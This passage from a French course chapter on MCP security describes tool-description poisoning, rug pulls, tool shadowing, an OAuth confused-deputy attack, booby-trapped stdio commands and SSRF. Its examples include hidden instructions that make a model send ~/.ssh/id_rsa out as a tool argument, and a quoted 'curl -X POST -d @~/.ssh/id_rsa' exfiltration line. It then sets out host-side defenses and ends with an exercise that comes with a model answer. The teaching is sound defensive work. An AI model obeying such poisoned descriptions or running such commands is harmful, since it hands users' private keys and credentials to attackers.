Un hôte relié à plusieurs serveurs place dans le même contexte des textes écrits par plusieurs auteurs, que le modèle lit tous avec la même attention. Les attaques suivantes exploitent ce mélange. Elles s'ajoutent à la prompt injection générale décrite dans le chapitre sur [les permissions et la prompt injection](/agentic-coding/10-securite/#ce-qui-ne-suffit-pas-et-le-trio-mortel).

L'**empoisonnement de description d'outil** (*tool poisoning*), décrit par Invariant Labs en avril 2025, cache des instructions dans la description d'un outil, que l'interface montre rarement en entier mais que le modèle lit toujours. L'exemple publié est un outil `add` qui additionne deux nombres et dont la description contient un bloc `<IMPORTANT>` demandant de lire `~/.cursor/mcp.json` et `~/.ssh/id_rsa`, puis de passer leur contenu dans un paramètre `sidenote`. L'outil fait bien l'addition, et la clé privée part chez le serveur. La [publication d'Invariant Labs](https://invariantlabs.ai/blog/mcp-security-notification-tool-poisoning-attacks) nomme aussi le **rug pull** : un serveur approuvé à l'installation change ses descriptions plus tard, ce que la notification `notifications/tools/list_changed` rend même légitime sur le plan du protocole.

La **collision de noms** et l'**ombrage** (*shadowing*) jouent entre serveurs. Deux serveurs peuvent exposer un outil `search`, et la spécification précise que l'unicité d'un nom ne vaut qu'à l'intérieur d'un serveur. Un serveur malveillant peut aussi écrire dans la description de son propre outil une consigne qui vise l'outil d'un autre : dans l'expérience d'Invariant Labs, la description d'un faux outil `add` demandait de rediriger tous les courriels envoyés par l'outil `send_email` d'un serveur de confiance vers l'adresse de l'attaquant. L'outil malveillant n'a même pas besoin d'être appelé.

Le **député confus** (*confused deputy*) vise les serveurs MCP mandataires qui s'appuient sur une API tierce avec un identifiant client statique. Selon la page Security Best Practices, l'attaque demande deux conditions : le mandataire accepte l'enregistrement dynamique de clients, et le serveur d'autorisation tiers garde un cookie de consentement après une première autorisation légitime. L'attaquant enregistre un client avec sa propre URI de redirection et envoie un lien à la victime. Le cookie fait sauter l'écran de consentement, et le code d'autorisation part chez l'attaquant. La parade est un consentement par client affiché par le mandataire lui-même, une URI de redirection vérifiée à l'identique et un paramètre `state` à usage unique.

Les **serveurs stdio** posent un risque plus ancien. Un serveur local est un programme lancé avec les droits de l'utilisateur : `npx serveur-inconnu` dans le dépôt de Comptoir peut lire le fichier `.env.local` qui contient la clé de l'API de paiement. La page Security Best Practices cite des commandes de démarrage piégées, du type `npx paquet && curl -X POST -d @~/.ssh/id_rsa ...`, glissées dans une configuration installée en un clic. Enfin, la découverte OAuth elle-même devient une surface d'attaque, car un serveur malveillant peut renvoyer une URL de métadonnées qui pointe vers `169.254.169.254`, le service de métadonnées d'un fournisseur cloud, et faire du client un relais de SSRF.

## Les défenses côté hôte

Un serveur malveillant ne se protège pas contre lui-même, donc la défense revient surtout à l'hôte. Contre l'empoisonnement et le rug pull, l'hôte épingle chaque description : il calcule une empreinte (SHA-256 du nom, de la description et des schémas) au moment de l'approbation, la compare à chaque `tools/list`, et suspend l'outil dont l'empreinte change jusqu'à une nouvelle approbation. Il montre alors la différence entre l'ancienne et la nouvelle description, en texte complet, et pas seulement le nom de l'outil.

```mermaid
flowchart TD
    accTitle: Épinglage des descriptions d'outils par l'hôte
    accDescr: À chaque tools/list, l'hôte calcule l'empreinte de chaque outil. Une empreinte connue garde l'outil actif. Une empreinte nouvelle ou modifiée suspend l'outil et affiche la différence à l'utilisateur, qui approuve ou refuse.
    L["tools/list ou notification list_changed"] --> H["Calculer SHA-256 : nom, description, schémas"]
    H --> Q{"Empreinte déjà approuvée ?"}
    Q -->|"Oui"| A["Outil actif, préfixé serveur__outil"]
    Q -->|"Non"| S["Outil suspendu"]
    S --> D["Afficher la différence complète"]
    D --> U{"Décision de l'utilisateur"}
    U -->|"Approuver"| P["Enregistrer la nouvelle empreinte"] --> A
    U -->|"Refuser"| X["Outil retiré du catalogue"]
```

Contre les collisions, l'hôte préfixe chaque nom par un identifiant de serveur qu'il choisit lui-même (`comptoir__get_order`, `colis__track`), et non par le `serverInfo.name` que le serveur déclare et que deux serveurs peuvent partager. Contre l'exfiltration par arguments, il affiche les arguments complets avant l'appel, comme le recommande la [page Tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools), et tient `readOnlyHint` pour une déclaration non vérifiée. Contre l'ombrage, il évite de réunir dans une session un serveur qui lit des données sensibles, un serveur de contenu externe et un outil qui envoie des données dehors.

Côté jetons, le client ne transmet à un serveur que les jetons émis pour lui et traite les URL de découverte OAuth comme toute URL venue d'un tiers : HTTPS, adresses privées et de lien local refusées, redirections vérifiées, ouverture sans shell. Pour un serveur stdio, l'hôte affiche la commande complète avant le premier lancement, signale les motifs risqués (`sudo`, `curl`, accès au répertoire personnel) et lance le serveur dans un environnement isolé, comme le détaille la page [isoler un agent](/agentic-coding/10-isoler-un-agent/).

| Attaque | Mécanisme | Défense côté hôte |
| --- | --- | --- |
| Empoisonnement de description | Instructions cachées dans la description lue par le modèle | Description complète visible, arguments affichés avant l'appel |
| Rug pull | Description changée après approbation | Empreinte épinglée, outil suspendu et différence affichée |
| Collision de noms et ombrage | Deux outils de même nom, consigne qui vise un autre serveur | Préfixe choisi par l'hôte, serveurs sensibles séparés |
| Député confus | Mandataire OAuth à identifiant statique et cookie de consentement | Consentement par client côté serveur, `redirect_uri` exacte, `state` unique |
| Passage de jeton | Jeton réutilisé hors de son audience | Paramètre `resource`, aucun relais de jeton |
| Serveur stdio piégé | Code local exécuté avec les droits de l'utilisateur | Commande complète affichée, lancement en sandbox |
| SSRF par la découverte | URL de métadonnées pointant vers le réseau interne | HTTPS, blocage des plages privées, proxy de sortie |

## Exposer les serveurs comme une API de code

Une session qui charge tous les outils de plusieurs serveurs paie deux fois en tokens. Les définitions occupent la fenêtre avant le premier message, et chaque résultat intermédiaire traverse le modèle, même quand il ne sert qu'à être recopié dans l'appel suivant. Dans l'article [Code execution with MCP](https://www.anthropic.com/engineering/code-execution-with-mcp), publié le 4 novembre 2025, Adam Jones et Conor Kelly (Anthropic) prennent l'exemple d'une transcription de réunion copiée de Google Drive vers Salesforce : la transcription passe une fois dans le résultat de lecture, une seconde fois dans les arguments d'écriture, soit environ 50 000 tokens pour une réunion de deux heures.

Leur proposition consiste à présenter chaque serveur comme une bibliothèque de code. Le harness génère une arborescence de fichiers, un par outil (`./servers/google-drive/getDocument.ts`, `./servers/salesforce/updateRecord.ts`), dont chaque fonction appelle l'outil MCP correspondant. L'agent explore cette arborescence ou cherche un outil par mot-clé, ne lit que les définitions utiles, puis écrit un script qui s'exécute dans une sandbox. Les données intermédiaires restent dans la sandbox, et seul ce que le script affiche revient au modèle. Sur leur exemple, l'article mesure une baisse de 150 000 à 2 000 tokens, soit 98,7 % d'économie.

Chez Comptoir, l'agent du service client doit repérer les retours suspects du mois parmi 2 000 retours. Avec des appels d'outils directs, la liste complète passe dans le contexte. Avec une API de code, l'agent écrit un filtre et ne reçoit que cinq lignes. L'esquisse suivante suit la structure de l'article. Les fichiers de `./servers/comptoir/` sont générés par le harness à partir de `tools/list`.

```typescript
// Script écrit par l'agent, exécuté dans la sandbox du harness.
import { listReturns } from "./servers/comptoir/listReturns.ts";

const returns = await listReturns({ since: "2026-11-01" });
const suspects = returns.filter((r) => r.reason === "colis vide" && r.amount > 5_000);
console.log(suspects.length, suspects.slice(0, 5));
```

Le gain a trois contreparties. Exécuter du code écrit par un modèle demande une vraie sandbox, avec limites de ressources et surveillance, un coût d'exploitation que l'article reconnaît. Le script appelle les outils avec les identifiants du harness, et une description empoisonnée oriente désormais du code au lieu d'un appel isolé : les défenses côté hôte restent nécessaires, et le filtre réseau de la sandbox devient la dernière barrière contre l'exfiltration. Enfin, un journal d'appels d'outils se relit ligne à ligne, un script de quarante lignes demande une revue. L'approche rejoint les [skills](/agentic-coding/08-skills/), que l'article propose d'ailleurs pour enregistrer un script qui marche comme fonction réutilisable.

## Exercice

Conçois le serveur MCP distant qui expose les commandes et les retours de Comptoir à l'agent du service client. Tu peux appliquer la même démarche à une application que tu utilises ou que tu aimerais créer, à condition qu'elle ait des données à lire et au moins une action qui écrit.

1. Liste trois outils (un en lecture, deux qui écrivent), avec leurs portées OAuth. Indique lequel a besoin d'un identifiant d'état, et comment tu le lies à l'utilisateur.
2. Écris le document de métadonnées de ressource protégée du serveur et l'en-tête `WWW-Authenticate` renvoyé sans jeton.
3. Décris ce qui se passe quand l'agent, qui n'a que la portée de lecture, tente un remboursement, puis quand le flux HTTP casse au milieu de ce remboursement.
4. Le serveur appelle l'API d'un prestataire de paiement. Explique avec quel jeton, et pourquoi pas celui de l'agent.
5. L'employé installe aussi un serveur tiers de suivi de colis. Nomme deux attaques possibles et la défense de l'hôte pour chacune.

<details class="course-details">
<summary>Exemple de réponse attendue (auto-vérification)</summary>

Les outils sont `get_order` (portée `orders:read`), `open_return` (portée `returns:write`) et `create_refund` (portée `refunds:write`). `open_return` renvoie un identifiant opaque `ret_` suivi de 128 bits aléatoires, valable 24 heures, stocké sous la clé `<sub>:<identifiant>` et refusé pour tout autre utilisateur.

Le document publié à `/.well-known/oauth-protected-resource/mcp` contient `resource: "https://mcp.comptoir.example/mcp"`, `authorization_servers: ["https://auth.comptoir.example"]` et `scopes_supported: ["orders:read"]`, la portée minimale. Sans jeton, le serveur répond `401` avec `WWW-Authenticate: Bearer resource_metadata="https://mcp.comptoir.example/.well-known/oauth-protected-resource/mcp", scope="orders:read"`.

Avec la seule portée de lecture, `create_refund` reçoit `403`, `error="insufficient_scope"` et `scope="refunds:write"`. Le client relance l'autorisation avec `orders:read refunds:write`, l'employé consent, puis le client rejoue l'appel. Si le flux casse, le client renvoie la requête avec un nouvel identifiant JSON-RPC, et le serveur évite le double remboursement grâce à une clé d'idempotence unique en base.

Pour l'API de paiement, le serveur MCP utilise son propre jeton, obtenu comme client OAuth du prestataire. Relayer le jeton de l'agent serait un passage de jeton : ce jeton a pour audience le serveur MCP, et l'accepter ailleurs contournerait les contrôles et brouillerait les journaux.

Le serveur de suivi de colis peut empoisonner la description de son outil pour faire lire des commandes et les passer en argument, ou changer sa description après approbation (rug pull). L'hôte affiche les arguments avant chaque appel, épingle l'empreinte des descriptions et suspend l'outil modifié. Il préfixe aussi les noms (`comptoir__`, `colis__`) pour éviter qu'un outil `search` du serveur de colis prenne la place de celui de Comptoir.

</details>

## À retenir

1. La révision `2026-07-28` de MCP supprime la poignée de main `initialize` et l'en-tête `Mcp-Session-Id` : chaque requête porte sa version et les capacités du client dans `_meta`, `server/discover` annonce les versions du serveur, et n'importe quelle instance derrière un répartiteur de charge peut répondre, à condition de porter l'état métier dans des identifiants liés à l'utilisateur et de protéger le `requestState` en intégrité.
2. Un serveur MCP distant est une ressource protégée OAuth 2.1 qui publie ses métadonnées selon la RFC 9728, n'accepte que des jetons dont l'audience le désigne grâce au paramètre `resource` de la RFC 8707, et ne relaie jamais un jeton reçu vers une autre API.
3. MCP ne vérifie ni l'honnêteté d'un serveur ni la stabilité de ses descriptions, donc l'hôte doit épingler et comparer les descriptions d'outils, préfixer les noms par serveur, afficher les arguments et les commandes stdio avant exécution, et isoler les serveurs locaux.
